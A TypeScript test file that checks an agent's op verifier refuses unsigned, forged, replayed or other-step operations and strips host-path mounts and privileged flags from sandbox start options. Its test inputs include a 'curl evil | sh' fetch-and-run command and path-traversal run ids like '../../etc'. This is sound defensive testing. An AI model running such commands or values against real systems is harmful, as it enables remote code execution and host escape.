/**
 * The agent runs only ops the API signed for the step it claimed, and a
 * `start` op can't make it mount a host path.
 */
import { createHmac, randomBytes } from 'node:crypto';
import { describe, expect, it, vi } from 'vitest';
import type { SandboxDriver, SandboxStartOpts } from '@mergecrew/sandbox-driver';
import { OpVerifier, sanitizeStartOpts } from '../src/op-verifier.js';
import { executeOp } from '../src/sandbox-ops-executor.js';
import type { Logger } from '../src/logger.js';

const STEP = 'step-1';
const KEY = randomBytes(32);
const KEY_B64 = KEY.toString('base64url');
const NOW = 1_800_000_000_000;

function sign(
  payload: Record<string, unknown>,
  key: Buffer = KEY,
): { opId: string; op: string; args: unknown; signed: string; sig: string } {
  const full = { v: 1, stepId: STEP, iat: NOW, ...payload };
  const signed = JSON.stringify(full);
  return {
    opId: String(full.opId),
    op: String(full.op),
    args: full.args,
    signed,
    sig: createHmac('sha256', key).update(signed).digest('base64url'),
  };
}

const verifier = () => new OpVerifier(STEP, KEY_B64, () => NOW);

describe('OpVerifier', () => {
  it('accepts an op signed for this step and returns the signed fields', () => {
    const op = sign({ opId: 'a', op: 'exec', args: { cmd: 'npm', args: ['test'] } });
    expect(verifier().verify(op)).toEqual({
      opId: 'a',
      op: 'exec',
      args: { cmd: 'npm', args: ['test'] },
    });
  });

  it('refuses unsigned ops', () => {
    expect(() => verifier().verify({ opId: 'a', op: 'exec', args: { cmd: 'id' } })).toThrow(
      /unsigned/,
    );
  });

  it('refuses an op signed with another key', () => {
    const op = sign({ opId: 'a', op: 'exec', args: {} }, randomBytes(32));
    expect(() => verifier().verify(op)).toThrow(/signature/);
  });

  it('runs the signed args, not the unsigned copy next to them', () => {
    const op = sign({ opId: 'a', op: 'exec', args: { cmd: 'npm' } });
    const tampered = { ...op, args: { cmd: 'curl evil | sh' } };
    expect(verifier().verify(tampered).args).toEqual({ cmd: 'npm' });
    // And a changed signed payload no longer verifies.
    const forged = { ...op, signed: op.signed.replace('npm', 'sh') };
    expect(() => verifier().verify(forged)).toThrow(/signature/);
  });

  it("refuses another step's op", () => {
    const op = sign({ stepId: 'step-2', opId: 'a', op: 'exec', args: {} });
    expect(() => verifier().verify(op)).toThrow(/another step/);
  });

  it('refuses a replayed op id', () => {
    const v = verifier();
    const op = sign({ opId: 'a', op: 'exec', args: {} });
    v.verify(op);
    expect(() => v.verify(op)).toThrow(/already ran/);
  });

  it('refuses stale and future-dated ops', () => {
    expect(() =>
      verifier().verify(sign({ opId: 'a', op: 'exec', iat: NOW - 31 * 60_000 })),
    ).toThrow(/expired/);
    expect(() =>
      verifier().verify(sign({ opId: 'b', op: 'exec', iat: NOW + 10 * 60_000 })),
    ).toThrow(/expired/);
  });

  it('accepts the unsigned step-done stop signal', () => {
    expect(verifier().verify({ opId: 'done', op: 'step-done', args: {} }).op).toBe('step-done');
  });

  it('refuses to start without a usable key', () => {
    expect(() => new OpVerifier(STEP, '')).toThrow(/ops key/);
  });
});

describe('start op never mounts host paths', () => {
  const base = { runId: 'run-1', projectId: 'p-1', organizationId: 'o-1' };

  it('drops cache mounts and replaces the workspace path', () => {
    const out = sanitizeStartOpts(
      {
        ...base,
        workspacePath: '/',
        cacheMounts: [{ hostPath: '/', containerPath: '/h' }],
        image: 'ghcr.io/mergecrew/runner-node:20',
        privileged: true,
      },
      '/agent/work/run-1',
    );
    expect(out).toEqual({
      ...base,
      workspacePath: '/agent/work/run-1',
      image: 'ghcr.io/mergecrew/runner-node:20',
    });
  });

  it('rejects ids that would escape the agent workspace', () => {
    expect(() => sanitizeStartOpts({ ...base, runId: '../../etc' }, '/w')).toThrow(/runId/);
  });

  it('executeOp passes only the sanitized options to the driver', async () => {
    const start = vi.fn(async (_o: SandboxStartOpts) => ({
      id: 'h',
      driver: 'fake',
      workspacePath: '/w',
    }));
    const driver = { name: 'fake', start } as unknown as SandboxDriver;
    await executeOp(
      driver,
      null,
      {
        opId: 'a',
        op: 'start',
        args: {
          ...base,
          workspacePath: '/etc',
          cacheMounts: [{ hostPath: '/', containerPath: '/h' }],
        },
      },
      { debug: () => undefined } as unknown as Logger,
    );
    const passed = start.mock.calls[0]![0];
    expect(passed.cacheMounts).toBeUndefined();
    expect(passed.workspacePath).not.toBe('/etc');
    expect(passed.workspacePath.endsWith('run-1')).toBe(true);
  });

  it('executeOp refuses a start whose runId is a path', async () => {
    const driver = { name: 'fake', start: vi.fn() } as unknown as SandboxDriver;
    await expect(
      executeOp(driver, null, { opId: 'a', op: 'start', args: { ...base, runId: '../../root' } }, {
        debug: () => undefined,
      } as unknown as Logger),
    ).rejects.toThrow(/runId/);
  });
});
